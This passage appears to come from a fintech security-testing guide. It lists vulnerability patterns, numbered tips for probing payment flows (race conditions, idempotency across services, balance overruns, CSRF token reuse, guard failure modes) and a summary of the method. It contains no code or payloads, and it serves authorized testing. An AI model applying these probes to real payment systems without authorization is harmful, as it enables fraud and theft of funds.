|`vendor-030`|An opaque id treated as a capability, so knowledge of the id is the boundary. T5.|
|`vendor-012`|Signature validity over a canonical form does not prove the consumed object was signed. T11.|
|`given-004`|A validator handles the value before it rejects it, so a rejection is unproven. T2, T7.|

## Pro tips

1. Test repetition before racing: a non-idempotent endpoint proves out sequentially; escalate to
   parallel only when sequential replay is blocked.
2. Audit the full actor, payer and beneficiary tuple: at least three identifiers, and authorization
   usually covers one.
3. Cross-service idempotency is the highest-yield pattern: each service may dedupe, the composition
   does not, so test the seams.
4. A per-resource CSRF token is leak-once-compromised-forever: a token tied to a resource can be reused
   indefinitely; check rotation after a successful write.
5. Freeze the balance to a round number before a race; the maximum overrun is (accepted - 1) times the
   amount, and the corrupted value must be proven authoritative by one follow-up action.
7. Read the ledger, not the writing response: a second endpoint that did not get the request is the
   only credible balance source.
8. Put numeric business parameters first: divisor, count, split, duration, frequency and rate are the
   invariant boundaries; probe minor units of different lengths.
9. For every confirm-arbitrary-value primitive (reference, merchant id, event id), check whether
   another flow merges or settles by it; test the undo path as hard as the forward path.
11. Check the failure mode of every guard: if the signature, fee or limit check errors, does the
    request still process?
12. When a flow spans UI and API, replay the API call without the UI preconditions; the UI is a
    convention, not an enforcement point.

## Summary

Fintech security is the enforcement of value invariants under adversarial sequencing, concurrency,
input and trust boundaries. Identify the value that moves, state the invariant, run the cheapest probe
against a control, read the delta from an endpoint that did not write it, then chain it to the
boundary it crosses. Rails belong to **payment-ecommerce**, funding arithmetic to
**card-funding-logic**, the method to **workflow-invariant-testing** and **business-logic**; the
archetype map, probes and evidence bar belong here.
